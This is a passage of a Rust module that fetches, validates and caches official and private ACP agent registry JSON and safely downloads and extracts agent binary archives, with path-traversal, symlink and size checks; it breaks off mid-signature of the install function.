//! Official & Private ACP Registry fetcher with local SQLite cache and offline degradation (R16).
//!
//! Fetches the community ACP Registry JSON plus any user-configured private
//! Registry JSON URLs, caches parsed entries locally in `app_settings`
//! (`acp_registry_cache_v1`), and degrades transparently to cached entries
//! (with clear warnings) when offline or unreachable.

use std::collections::BTreeMap;
use std::fs::{self, File};
use std::io::{Cursor, Read, Write};
use std::path::{Component, Path, PathBuf};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use rusqlite::{params, OptionalExtension};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};

use crate::database::Database;

use super::custom_agents::{self, AcpCustomAgent, AcpCustomAgentEnvVar};

pub const OFFICIAL_REGISTRY_ID: &str = "official";
pub const OFFICIAL_REGISTRY_NAME: &str = "Official ACP Registry";
pub const OFFICIAL_REGISTRY_URL: &str =
    "https://cdn.agentclientprotocol.com/registry/v1/latest/registry.json";

const SOURCES_KEY: &str = "acp_registry_sources_v1";
const CACHE_KEY: &str = "acp_registry_cache_v1";
const MANAGED_BINS_DIR: &str = "acp-registry-bins";
const MAX_PRIVATE_SOURCES: usize = 16;
const MAX_ENTRIES_PER_SOURCE: usize = 256;
const MAX_RESPONSE_BYTES: usize = 2 * 1024 * 1024;
const MAX_ARCHIVE_BYTES: u64 = 256 * 1024 * 1024;
const MAX_EXTRACTED_BYTES: u64 = 512 * 1024 * 1024;
const MAX_ARCHIVE_ENTRIES: usize = 4096;
const FETCH_TIMEOUT: Duration = Duration::from_secs(10);
const DOWNLOAD_TIMEOUT: Duration = Duration::from_secs(180);

/// One configured ACP Registry JSON source (official built-in or user-added private URL).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AcpRegistrySource {
    pub id: String,
    pub name: String,
    pub url: String,
    pub official: bool,
    pub enabled: bool,
}

/// One parsed agent entry from an ACP Registry JSON document.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AcpRegistryEntry {
    pub id: String,
    pub name: String,
    pub version: String,
    pub description: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub repository: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub homepage: Option<String>,
    pub command: String,
    pub args: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub package_spec: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub archive_sha256: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub env: Option<BTreeMap<String, String>>,
    pub source_id: String,
    pub source_name: String,
    pub source_url: String,
}

/// Result returned to the desktop Registry browser (supports live fetch and offline cache fallback).
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AcpRegistryFetchResult {
    pub entries: Vec<AcpRegistryEntry>,
    pub sources: Vec<AcpRegistrySource>,
    pub from_cache: bool,
    pub cached_at: Option<u64>,
    pub warnings: Vec<String>,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
struct SourcesDoc {
    version: u32,
    sources: Vec<AcpRegistrySource>,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
struct CacheDoc {
    version: u32,
    cached_at: u64,
    entries: Vec<AcpRegistryEntry>,
}

fn unix_now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

pub fn official_source() -> AcpRegistrySource {
    AcpRegistrySource {
        id: OFFICIAL_REGISTRY_ID.into(),
        name: OFFICIAL_REGISTRY_NAME.into(),
        url: OFFICIAL_REGISTRY_URL.into(),
        official: true,
        enabled: true,
    }
}

fn validate_registry_url(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 2048 || trimmed.chars().any(char::is_control) {
        return Err("Registry URL 无效".into());
    }
    let parsed = url::Url::parse(trimmed).map_err(|_| "Registry URL 格式不正确".to_string())?;
    let is_loopback = parsed
        .host_str()
        .is_some_and(|h| h == "localhost" || h == "127.0.0.1" || h == "::1" || h == "[::1]");
    match parsed.scheme() {
        "https" => Ok(trimmed.to_owned()),
        "http" if is_loopback => Ok(trimmed.to_owned()),
        _ => Err("私有 ACP Registry URL 必须使用 https://（本机回环调试允许 http://127.0.0.1）".into()),
    }
}

/// List configured ACP Registry sources (always includes official source first).
pub fn list_sources(db: &Database) -> Vec<AcpRegistrySource> {
    let raw: Option<String> = db
        .with_read_connection(|conn| {
            conn.query_row(
                "SELECT value FROM app_settings WHERE key = ?1",
                [SOURCES_KEY],
                |row| row.get(0),
            )
            .optional()
            .map_err(|e| e.to_string())
        })
        .ok()
        .flatten();
    let mut stored = raw
        .as_deref()
        .and_then(|text| serde_json::from_str::<SourcesDoc>(text).ok())
        .filter(|doc| doc.version == 1)
        .map(|doc| doc.sources)
        .unwrap_or_default();
    if !stored.iter().any(|s| s.id == OFFICIAL_REGISTRY_ID) {
        stored.insert(0, official_source());
    }
    stored
}

fn write_sources(db: &Database, sources: &[AcpRegistrySource]) -> Result<(), String> {
    let encoded = serde_json::to_string(&SourcesDoc {
        version: 1,
        sources: sources.to_vec(),
    })
    .map_err(|e| e.to_string())?;
    db.with_connection(|conn| {
        conn.execute(
            "INSERT INTO app_settings (key, value) VALUES (?1, ?2)
             ON CONFLICT(key) DO UPDATE SET value = excluded.value",
            params![SOURCES_KEY, encoded],
        )
        .map(|_| ())
        .map_err(|e| e.to_string())
    })
}

/// Save a private ACP Registry source or toggle the official source's enabled flag.
pub fn save_source(db: &Database, mut source: AcpRegistrySource) -> Result<Vec<AcpRegistrySource>, String> {
    let mut sources = list_sources(db);
    if source.id == OFFICIAL_REGISTRY_ID {
        if let Some(off) = sources.iter_mut().find(|s| s.id == OFFICIAL_REGISTRY_ID) {
            off.enabled = source.enabled;
        }
        write_sources(db, &sources)?;
        return Ok(sources);
    }
    let name = source.name.trim();
    if name.is_empty() || name.chars().count() > 120 || name.chars().any(char::is_control) {
        return Err("Registry 名称不能为空且不能包含控制字符".into());
    }
    source.name = name.to_owned();
    source.url = validate_registry_url(&source.url)?;
    source.official = false;
    if source.id.trim().is_empty() {
        source.id = format!("private-{}", uuid::Uuid::new_v4());
    }
    match sources.iter_mut().find(|s| s.id == source.id) {
        Some(existing) => *existing = source,
        None => {
            let private_count = sources.iter().filter(|s| !s.official).count();
            if private_count >= MAX_PRIVATE_SOURCES {
                return Err(format!("私有 Registry 数量不能超过 {MAX_PRIVATE_SOURCES} 个"));
            }
            sources.push(source);
        }
    }
    write_sources(db, &sources)?;
    Ok(sources)
}

pub fn delete_source(db: &Database, id: &str) -> Result<Vec<AcpRegistrySource>, String> {
    if id == OFFICIAL_REGISTRY_ID {
        return Err("内置官方 ACP Registry 不能删除，可选择禁用".into());
    }
    let mut sources = list_sources(db);
    let before = sources.len();
    sources.retain(|s| s.id != id);
    if sources.len() == before {
        return Err("该 Registry 来源不存在".into());
    }
    write_sources(db, &sources)?;
    Ok(sources)
}

fn read_cache(db: &Database) -> Option<CacheDoc> {
    let raw: Option<String> = db
        .with_read_connection(|conn| {
            conn.query_row(
                "SELECT value FROM app_settings WHERE key = ?1",
                [CACHE_KEY],
                |row| row.get(0),
            )
            .optional()
            .map_err(|e| e.to_string())
        })
        .ok()
        .flatten();
    raw.as_deref()
        .and_then(|text| serde_json::from_str::<CacheDoc>(text).ok())
        .filter(|doc| doc.version == 1)
}

fn write_cache(db: &Database, entries: &[AcpRegistryEntry]) -> Result<u64, String> {
    let now = unix_now_ms();
    let encoded = serde_json::to_string(&CacheDoc {
        version: 1,
        cached_at: now,
        entries: entries.to_vec(),
    })
    .map_err(|e| e.to_string())?;
    db.with_connection(|conn| {
        conn.execute(
            "INSERT INTO app_settings (key, value) VALUES (?1, ?2)
             ON CONFLICT(key) DO UPDATE SET value = excluded.value",
            params![CACHE_KEY, encoded],
        )
        .map(|_| ())
        .map_err(|e| e.to_string())
    })?;
    Ok(now)
}

fn current_platform_keys() -> &'static [&'static str] {
    #[cfg(all(target_os = "macos", target_arch = "aarch64"))]
    return &["darwin-aarch64", "macos-arm64", "darwin-arm64"];
    #[cfg(all(target_os = "macos", target_arch = "x86_64"))]
    return &["darwin-x86_64", "macos-x64", "darwin-x64"];
    #[cfg(all(target_os = "windows", target_arch = "x86_64"))]
    return &["windows-x86_64", "win32-x64", "windows-x64"];
    #[cfg(all(target_os = "windows", target_arch = "aarch64"))]
    return &["windows-aarch64", "win32-arm64", "windows-arm64"];
    #[cfg(all(target_os = "linux", target_arch = "aarch64"))]
    return &["linux-aarch64", "linux-arm64"];
    #[cfg(not(any(
        all(target_os = "macos", target_arch = "aarch64"),
        all(target_os = "macos", target_arch = "x86_64"),
        all(target_os = "windows", target_arch = "x86_64"),
        all(target_os = "windows", target_arch = "aarch64"),
        all(target_os = "linux", target_arch = "aarch64"),
    )))]
    return &["linux-x86_64", "linux-x64"];
}

fn clean_opt(value: Option<&str>, max: usize) -> Option<String> {
    let trimmed = value?.trim();
    if trimmed.is_empty() || trimmed.chars().count() > max || trimmed.chars().any(char::is_control) {
        return None;
    }
    Some(trimmed.to_owned())
}

fn str_field<'a>(obj: &'a Value, keys: &[&str]) -> Option<&'a str> {
    keys.iter()
        .find_map(|k| obj.get(*k).and_then(Value::as_str))
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

fn string_vec(val: Option<&Value>) -> Vec<String> {
    val.and_then(Value::as_array)
        .map(|arr| {
            arr.iter()
                .filter_map(Value::as_str)
                .map(ToOwned::to_owned)
                .take(64)
                .collect()
        })
        .unwrap_or_default()
}

struct ExtractedDistribution {
    command: String,
    args: Vec<String>,
    package_spec: Option<String>,
    archive_sha256: Option<String>,
    env: Option<BTreeMap<String, String>>,
}

fn clean_sha256(value: Option<&str>) -> Option<String> {
    let trimmed = value?.trim();
    if trimmed.len() == 64 && trimmed.bytes().all(|b| b.is_ascii_hexdigit()) {
        Some(trimmed.to_ascii_lowercase())
    } else {
        None
    }
}

fn extract_env_map(val: Option<&Value>) -> Option<BTreeMap<String, String>> {
    let obj = val.and_then(Value::as_object)?;
    let mut map = BTreeMap::new();
    for (key, value) in obj.iter().take(64) {
        let trimmed_key = key.trim();
        if trimmed_key.is_empty()
            || trimmed_key.len() > 128
            || trimmed_key.contains('=')
            || !trimmed_key
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'_')
            || trimmed_key.as_bytes()[0].is_ascii_digit()
        {
            continue;
        }
        let Some(raw_val) = value.as_str() else {
            continue;
        };
        if raw_val.chars().count() > 1024 || raw_val.chars().any(char::is_control) {
            continue;
        }
        map.insert(trimmed_key.to_owned(), raw_val.to_owned());
    }
    if map.is_empty() {
        None
    } else {
        Some(map)
    }
}

fn extract_distribution(item: &Value) -> Option<ExtractedDistribution> {
    // 1. Direct private-registry shape: { command, args, package, env }
    if let Some(cmd) = clean_opt(str_field(item, &["command", "cmd"]), 512) {
        let args = string_vec(item.get("args"));
        let pkg = clean_opt(str_field(item, &["package", "packageSpec"]), 1024);
        let sha256 = clean_sha256(str_field(item, &["archiveSha256", "sha256"]));
        let env = extract_env_map(item.get("env"));
        return Some(ExtractedDistribution {
            command: cmd,
            args,
            package_spec: pkg,
            archive_sha256: sha256,
            env,
        });
    }

    // 2. Official ACP Registry v1 `distribution` shape: { npx, uvx, binary }
    let dist = item.get("distribution")?.as_object()?;
    if let Some(npx) = dist.get("npx").and_then(Value::as_object) {
        let pkg = clean_opt(npx.get("package").and_then(Value::as_str), 512)?;
        let mut args = vec!["-y".into(), pkg.clone()];
        args.extend(string_vec(npx.get("args")));
        let env = extract_env_map(npx.get("env"));
        return Some(ExtractedDistribution {
            command: "npx".into(),
            args,
            package_spec: Some(format!("npx:{pkg}")),
            archive_sha256: None,
            env,
        });
    }
    if let Some(uvx) = dist.get("uvx").and_then(Value::as_object) {
        let pkg = clean_opt(uvx.get("package").and_then(Value::as_str), 512)?;
        let mut args = vec![pkg.clone()];
        args.extend(string_vec(uvx.get("args")));
        let env = extract_env_map(uvx.get("env"));
        return Some(ExtractedDistribution {
            command: "uvx".into(),
            args,
            package_spec: Some(format!("uvx:{pkg}")),
            archive_sha256: None,
            env,
        });
    }
    if let Some(binary) = dist.get("binary").and_then(Value::as_object) {
        // Strictly match the current OS/architecture; never silently install another platform's binary.
        let target = current_platform_keys()
            .iter()
            .find_map(|k| binary.get(*k))
            .and_then(Value::as_object)?;
        let cmd = clean_opt(
            target
                .get("cmd")
                .or_else(|| target.get("command"))
                .and_then(Value::as_str),
            512,
        )?;
        let args = string_vec(target.get("args"));
        let archive = clean_opt(target.get("archive").and_then(Value::as_str), 1024)
            .and_then(|raw| validate_registry_url(&raw).ok());
        let sha256 = clean_sha256(target.get("sha256").and_then(Value::as_str));
        let env = extract_env_map(target.get("env"));
        return Some(ExtractedDistribution {
            command: cmd,
            args,
            package_spec: archive,
            archive_sha256: sha256,
            env,
        });
    }
    None
}

/// Parse an official or private ACP Registry JSON document into validated entries.
pub fn parse_registry_json(
    raw: &str,
    source: &AcpRegistrySource,
) -> Result<Vec<AcpRegistryEntry>, String> {
    let parsed: Value =
        serde_json::from_str(raw).map_err(|err| format!("Registry JSON 解析失败：{err}"))?;
    let list = parsed
        .get("agents")
        .and_then(Value::as_array)
        .or_else(|| parsed.as_array())
        .ok_or_else(|| "Registry JSON 缺少 agents 数组".to_string())?;

    let mut out = Vec::new();
    for item in list.iter().take(MAX_ENTRIES_PER_SOURCE) {
        let Some(id) = clean_opt(str_field(item, &["id", "slug"]), 128) else {
            continue;
        };
        let Some(name) = clean_opt(str_field(item, &["name", "title"]), 120) else {
            continue;
        };
        let Some(dist) = extract_distribution(item) else {
            continue;
        };
        if dist
            .command
            .chars()
            .any(|c| matches!(c, '\n' | '\r' | ';' | '|' | '&' | '`' | '$'))
        {
            continue;
        }
        let version = clean_opt(str_field(item, &["version"]), 64).unwrap_or_else(|| "latest".into());
        let description = clean_opt(str_field(item, &["description", "summary"]), 1024)
            .unwrap_or_default();
        let repository = clean_opt(str_field(item, &["repository", "repo"]), 1024);
        let homepage = clean_opt(str_field(item, &["homepage", "website"]), 1024);

        out.push(AcpRegistryEntry {
            id,
            name,
            version,
            description,
            repository,
            homepage,
            command: dist.command,
            args: dist.args,
            package_spec: dist.package_spec,
            archive_sha256: dist.archive_sha256,
            env: dist.env,
            source_id: source.id.clone(),
            source_name: source.name.clone(),
            source_url: source.url.clone(),
        });
    }
    Ok(out)
}

fn fetch_url_text(url: &str) -> Result<String, String> {
    let client = reqwest::blocking::Client::builder()
        .timeout(FETCH_TIMEOUT)
        .user_agent(format!("Cliora/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|err| format!("无法创建 HTTP 客户端：{err}"))?;
    let resp = client
        .get(url)
        .send()
        .map_err(|err| format!("网络请求失败：{err}"))?;
    if !resp.status().is_success() {
        return Err(format!("HTTP 状态异常：{}", resp.status().as_u16()));
    }
    let bytes = resp
        .bytes()
        .map_err(|err| format!("读取响应失败：{err}"))?;
    if bytes.len() > MAX_RESPONSE_BYTES {
        return Err("Registry 响应超出 2 MiB 大小限制".into());
    }
    String::from_utf8(bytes.to_vec()).map_err(|_| "Registry 响应不是有效的 UTF-8 文本".into())
}

/// Fetch enabled ACP Registry sources; if `cache_only` is true or network fails,
/// degrade cleanly to the locally cached entries in SQLite with diagnostic warnings.
pub fn fetch(db: &Database, cache_only: bool) -> AcpRegistryFetchResult {
    let sources = list_sources(db);
    let cached = read_cache(db);
    if cache_only {
        return AcpRegistryFetchResult {
            entries: cached.as_ref().map(|c| c.entries.clone()).unwrap_or_default(),
            sources,
            from_cache: true,
            cached_at: cached.as_ref().map(|c| c.cached_at),
            warnings: Vec::new(),
        };
    }

    let enabled_sources: Vec<AcpRegistrySource> =
        sources.iter().filter(|s| s.enabled).cloned().collect();
    let mut fresh_entries = Vec::new();
    let mut warnings = Vec::new();
    let mut any_succeeded = false;

    for source in &enabled_sources {
        match fetch_url_text(&source.url).and_then(|raw| parse_registry_json(&raw, source)) {
            Ok(entries) => {
                any_succeeded = true;
                fresh_entries.extend(entries);
            }
            Err(err) => {
                warnings.push(format!("{}（{}）：{}", source.name, source.url, err));
            }
        }
    }

    if any_succeeded {
        // If some sources failed while another succeeded, preserve cached entries for the failed sources.
        if !warnings.is_empty() {
            if let Some(cache) = &cached {
                let succeeded_ids: std::collections::HashSet<String> = fresh_entries
                    .iter()
                    .map(|e| e.source_id.clone())
                    .collect();
                for entry in &cache.entries {
                    if !succeeded_ids.contains(entry.source_id.as_str())
                        && enabled_sources.iter().any(|s| s.id == entry.source_id)
                    {
                        fresh_entries.push(entry.clone());
                    }
                }
            }
        }
        let cached_at = write_cache(db, &fresh_entries).ok();
        AcpRegistryFetchResult {
            entries: fresh_entries,
            sources,
            from_cache: false,
            cached_at,
            warnings,
        }
    } else if let Some(cache) = cached {
        warnings.push("当前处于离线或网络不可达状态，已降级展示本地缓存的 Registry 清单".into());
        AcpRegistryFetchResult {
            entries: cache.entries,
            sources,
            from_cache: true,
            cached_at: Some(cache.cached_at),
            warnings,
        }
    } else {
        AcpRegistryFetchResult {
            entries: Vec::new(),
            sources,
            from_cache: false,
            cached_at: None,
            warnings,
        }
    }
}

pub fn managed_bins_root(app_data_dir: &Path) -> PathBuf {
    app_data_dir.join(MANAGED_BINS_DIR)
}

fn sanitize_dir_segment(raw: &str, fallback: &str) -> String {
    let cleaned: String = raw
        .trim()
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.') {
                c
            } else {
                '_'
            }
        })
        .take(96)
        .collect();
    let trimmed = cleaned.trim_matches('.');
    if trimmed.is_empty() {
        fallback.to_owned()
    } else {
        trimmed.to_owned()
    }
}

fn sanitize_relative_path(raw: &Path) -> Result<PathBuf, String> {
    let mut out = PathBuf::new();
    for component in raw.components() {
        match component {
            Component::CurDir => {}
            Component::Normal(part) => {
                let text = part
                    .to_str()
                    .ok_or_else(|| "压缩包包含无效路径字符".to_string())?;
                if text.is_empty() || text.contains('\0') {
                    return Err("压缩包包含非法路径".into());
                }
                out.push(part);
            }
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(format!("拒绝越界路径：{}", raw.display()));
            }
        }
    }
    if out.as_os_str().is_empty() {
        return Err("路径不能为空".into());
    }
    Ok(out)
}

fn validate_relative_symlink(entry_rel: &Path, target: &Path) -> Result<(), String> {
    if target.is_absolute() {
        return Err(format!("拒绝绝对符号链接：{}", target.display()));
    }
    let mut depth: usize = entry_rel
        .parent()
        .map(|p| p.components().count())
        .unwrap_or(0);
    for component in target.components() {
        match component {
            Component::CurDir => {}
            Component::Normal(_) => depth += 1,
            Component::ParentDir => {
                if depth == 0 {
                    return Err(format!("拒绝越界符号链接：{}", target.display()));
                }
                depth -= 1;
            }
            Component::RootDir | Component::Prefix(_) => {
                return Err(format!("拒绝绝对符号链接：{}", target.display()));
            }
        }
    }
    Ok(())
}

fn hex_lower(bytes: &[u8]) -> String {
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let mut out = String::with_capacity(bytes.len() * 2);
    for &b in bytes {
        out.push(HEX[(b >> 4) as usize] as char);
        out.push(HEX[(b & 0x0f) as usize] as char);
    }
    out
}

fn is_archive_download_url(spec: &str) -> bool {
    validate_registry_url(spec).is_ok()
}

fn download_archive_bytes(url: &str) -> Result<Vec<u8>, String> {
    let validated = validate_registry_url(url)?;
    let client = reqwest::blocking::Client::builder()
        .connect_timeout(Duration::from_secs(15))
        .timeout(DOWNLOAD_TIMEOUT)
        .user_agent(format!("Cliora/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|err| format!("无法创建下载客户端：{err}"))?;
    let resp = client
        .get(&validated)
        .send()
        .map_err(|err| format!("下载 Agent 二进制包失败：{err}"))?;
    if !resp.status().is_success() {
        return Err(format!(
            "下载 Agent 二进制包失败（HTTP {}）",
            resp.status().as_u16()
        ));
    }
    if let Some(len) = resp.content_length() {
        if len > MAX_ARCHIVE_BYTES {
            return Err("Agent 二进制包超出 256 MiB 大小限制".into());
        }
    }
    let mut limited = resp.take(MAX_ARCHIVE_BYTES + 1);
    let mut buf = Vec::new();
    limited
        .read_to_end(&mut buf)
        .map_err(|err| format!("读取下载内容失败：{err}"))?;
    if (buf.len() as u64) > MAX_ARCHIVE_BYTES {
        return Err("Agent 二进制包超出 256 MiB 大小限制".into());
    }
    if buf.is_empty() {
        return Err("下载的 Agent 二进制包为空".into());
    }
    Ok(buf)
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum ArchiveFormat {
    Zip,
    TarGz,
    TarZst,
    TarBz2,
    Tar,
    RawBinary,
}

fn detect_archive_format(bytes: &[u8], archive_url: &str) -> ArchiveFormat {
    // 1. Magic bytes first (handles download URLs with query parameters or no file extension).
    if bytes.len() >= 4 && &bytes[0..4] == b"PK\x03\x04" {
        return ArchiveFormat::Zip;
    }
    if bytes.len() >= 2 && bytes[0] == 0x1f && bytes[1] == 0x8b {
        return ArchiveFormat::TarGz;
    }
    if bytes.len() >= 4 && bytes[0..4] == [0x28, 0xb5, 0x2f, 0xfd] {
        return ArchiveFormat::TarZst;
    }
    if bytes.len() >= 3 && &bytes[0..3] == b"BZh" {
        return ArchiveFormat::TarBz2;
    }
    if bytes.len() >= 262 && &bytes[257..262] == b"ustar" {
        return ArchiveFormat::Tar;
    }

    // 2. Fallback to URL path suffix.
    let path_lower = url::Url::parse(archive_url)
        .map(|u| u.path().to_ascii_lowercase())
        .unwrap_or_else(|_| archive_url.to_ascii_lowercase());
    if path_lower.ends_with(".zip") {
        ArchiveFormat::Zip
    } else if path_lower.ends_with(".tar.gz") || path_lower.ends_with(".tgz") {
        ArchiveFormat::TarGz
    } else if path_lower.ends_with(".tar.zst") || path_lower.ends_with(".tzst") {
        ArchiveFormat::TarZst
    } else if path_lower.ends_with(".tar.bz2") || path_lower.ends_with(".tbz2") {
        ArchiveFormat::TarBz2
    } else if path_lower.ends_with(".tar") {
        ArchiveFormat::Tar
    } else {
        ArchiveFormat::RawBinary
    }
}

#[cfg(unix)]
fn set_unix_mode(path: &Path, mode: u32) -> Result<(), String> {
    use std::os::unix::fs::PermissionsExt;
    fs::set_permissions(path, fs::Permissions::from_mode(mode))
        .map_err(|err| format!("设置文件权限失败（{}）：{err}", path.display()))
}

#[cfg(not(unix))]
fn set_unix_mode(_path: &Path, _mode: u32) -> Result<(), String> {
    Ok(())
}

fn ensure_executable(path: &Path) -> Result<(), String> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let meta = fs::metadata(path)
            .map_err(|err| format!("读取可执行文件权限失败（{}）：{err}", path.display()))?;
        let mode = meta.permissions().mode();
        if mode & 0o111 == 0 {
            set_unix_mode(path, (mode & 0o777) | 0o755)?;
        }
    }
    #[cfg(not(unix))]
    let _ = path;
    Ok(())
}

fn extract_tar_safely<R: Read>(reader: R, dest: &Path) -> Result<(), String> {
    let mut archive = tar::Archive::new(reader);
    let mut total_bytes: u64 = 0;
    let mut entry_count: usize = 0;

    let entries = archive
        .entries()
        .map_err(|err| format!("解析 tar 压缩包失败：{err}"))?;
    for item in entries {
        entry_count += 1;
        if entry_count > MAX_ARCHIVE_ENTRIES {
            return Err("压缩包内文件数量超出安全限制".into());
        }
        let entry = item.map_err(|err| format!("读取 tar 条目失败：{err}"))?;
        let raw_path = entry
            .path()
            .map_err(|err| format!("读取 tar 条目路径失败：{err}"))?
            .into_owned();
        if raw_path == Path::new(".") || raw_path.as_os_str().is_empty() {
            continue;
        }
        let rel = sanitize_relative_path(&raw_path)?;
        let out_path = dest.join(&rel);
        let entry_type = entry.header().entry_type();

        if entry_type.is_dir() {
            fs::create_dir_all(&out_path)
                .map_err(|err| format!("创建目录失败（{}）：{err}", out_path.display()))?;
            continue;
        }
        if entry_type.is_symlink() {
            let link_target = entry
                .link_name()
                .map_err(|err| format!("读取符号链接目标失败：{err}"))?
                .ok_or_else(|| "符号链接缺少目标路径".to_string())?
                .into_owned();
            validate_relative_symlink(&rel, &link_target)?;
            if let Some(parent) = out_path.parent() {
                fs::create_dir_all(parent)
                    .map_err(|err| format!("创建目录失败（{}）：{err}", parent.display()))?;
            }
            #[cfg(unix)]
            {
                let _ = fs::remove_file(&out_path);
                std::os::unix::fs::symlink(&link_target, &out_path)
                    .map_err(|err| format!("创建符号链接失败（{}）：{err}", out_path.display()))?;
            }
            continue;
        }
        if !entry_type.is_file() {
            return Err(format!("压缩包包含不支持的条目类型：{}", raw_path.display()));
        }

        let remaining = MAX_EXTRACTED_BYTES.saturating_sub(total_bytes);
        if let Some(parent) = out_path.parent() {
            fs::create_dir_all(parent)
                .map_err(|err| format!("创建目录失败（{}）：{err}", parent.display()))?;
        }
        let mode = entry.header().mode().ok();
        let mut file = File::create(&out_path)
            .map_err(|err| format!("写入文件失败（{}）：{err}", out_path.display()))?;
        let mut limited = entry.take(remaining + 1);
        let written = std::io::copy(&mut limited, &mut file)
            .map_err(|err| format!("解压文件失败（{}）：{err}", out_path.display()))?;
        total_bytes = total_bytes.saturating_add(written);
        if total_bytes > MAX_EXTRACTED_BYTES {
            return Err("压缩包解压体积超出 512 MiB 安全限制".into());
        }
        if let Some(m) = mode {
            let perms = if m & 0o111 != 0 { 0o755 } else { 0o644 };
            set_unix_mode(&out_path, perms)?;
        }
    }
    Ok(())
}

fn extract_zip_safely(bytes: &[u8], dest: &Path) -> Result<(), String> {
    let mut archive = zip::ZipArchive::new(Cursor::new(bytes))
        .map_err(|err| format!("解析 zip 压缩包失败：{err}"))?;
    if archive.len() > MAX_ARCHIVE_ENTRIES {
        return Err("压缩包内文件数量超出安全限制".into());
    }
    let mut total_bytes: u64 = 0;

    for idx in 0..archive.len() {
        let entry = archive
            .by_index(idx)
            .map_err(|err| format!("读取 zip 条目失败：{err}"))?;
        let enclosed = entry
            .enclosed_name()
            .ok_or_else(|| {
                format!(
                    "拒绝越界路径：{}",
                    entry.name().unwrap_or_else(|_| "<invalid>".into())
                )
            })?;
        let rel = sanitize_relative_path(&enclosed)?;
        let out_path = dest.join(&rel);
        let unix_mode = entry.unix_mode();

        // Reject zip symlinks that could escape the staging root.
        if unix_mode.is_some_and(|m| (m & 0o170000) == 0o120000) {
            let mut target_text = String::new();
            let _ = entry.take(2048).read_to_string(&mut target_text);
            let target_path = PathBuf::from(target_text.trim());
            validate_relative_symlink(&rel, &target_path)?;
            if let Some(parent) = out_path.parent() {
                fs::create_dir_all(parent)
                    .map_err(|err| format!("创建目录失败（{}）：{err}", parent.display()))?;
            }
            #[cfg(unix)]
            {
                let _ = fs::remove_file(&out_path);
                std::os::unix::fs::symlink(&target_path, &out_path)
                    .map_err(|err| format!("创建符号链接失败（{}）：{err}", out_path.display()))?;
            }
            continue;
        }

        if entry.is_dir() {
            fs::create_dir_all(&out_path)
                .map_err(|err| format!("创建目录失败（{}）：{err}", out_path.display()))?;
            continue;
        }
        if let Some(parent) = out_path.parent() {
            fs::create_dir_all(parent)
                .map_err(|err| format!("创建目录失败（{}）：{err}", parent.display()))?;
        }
        let remaining = MAX_EXTRACTED_BYTES.saturating_sub(total_bytes);
        let mut out_file = File::create(&out_path)
            .map_err(|err| format!("写入文件失败（{}）：{err}", out_path.display()))?;
        let mut limited = entry.take(remaining + 1);
        let written = std::io::copy(&mut limited, &mut out_file)
            .map_err(|err| format!("解压文件失败（{}）：{err}", out_path.display()))?;
        total_bytes = total_bytes.saturating_add(written);
        if total_bytes > MAX_EXTRACTED_BYTES {
            return Err("压缩包解压体积超出 512 MiB 安全限制".into());
        }
        if let Some(m) = unix_mode {
            let perms = if m & 0o111 != 0 { 0o755 } else { 0o644 };
            set_unix_mode(&out_path, perms)?;
        }
    }
    Ok(())
}

fn resolve_extracted_executable(staging: &Path, cmd: &str) -> Result<PathBuf, String> {
    let normalized = cmd.trim().replace('\\', "/");
    let cmd_rel = sanitize_relative_path(Path::new(&normalized))
        .map_err(|_| format!("Registry 声明的可执行路径无效：{cmd}"))?;

    let mut candidates = vec![cmd_rel.clone()];
    #[cfg(windows)]
    if cmd_rel.extension().is_none() {
        let mut with_exe = cmd_rel.clone();
        with_exe.set_extension("exe");
        candidates.push(with_exe);
    }

    // If the archive wraps everything in a single top-level directory and `cmd` is a bare filename, check inside it.
    if cmd_rel.components().count() == 1 {
        if let Ok(entries) = fs::read_dir(staging) {
            let top_dirs: Vec<PathBuf> = entries
                .flatten()
                .map(|e| e.path())
                .filter(|p| p.is_dir())
                .collect();
            if top_dirs.len() == 1 {
                if let Some(dir_name) = top_dirs[0].file_name() {
                    let nested = PathBuf::from(dir_name).join(&cmd_rel);
                    candidates.push(nested);
                }
            }
        }
    }

    let canonical_root = staging
        .canonicalize()
        .map_err(|err| format!("无法校验解压目录：{err}"))?;

    for rel in candidates {
        let full = staging.join(&rel);
        if !full.exists() {
            continue;
        }
        let canonical = full
            .canonicalize()
            .map_err(|err| format!("无法解析可执行文件路径：{err}"))?;
        if !canonical.starts_with(&canonical_root) {
            return Err(format!("可执行文件指向解压目录之外：{cmd}"));
        }
        if canonical.is_file() {
            ensure_executable(&full)?;
            return Ok(rel);
        }
    }

    Err(format!(
        "解压完成但未找到预期的可执行文件 `{cmd}`，请检查该 Agent 的发布包结构"
    ))
}

/// Download, verify (when `expected_sha256` is provided), and safely extract a binary
/// ACP Registry distribution into `<app_data_dir>/acp-registry-bins/<agent_id>/<version>/`,
/// returning the absolute path of the ready-to-run executable.
pub fn install_binary_archive(
    app_data_dir: &Path,
    agent_id: &str,
    version: &str,
    archive_url: &str,
    cmd: &str,
    expected_sha256: Option<&str>,
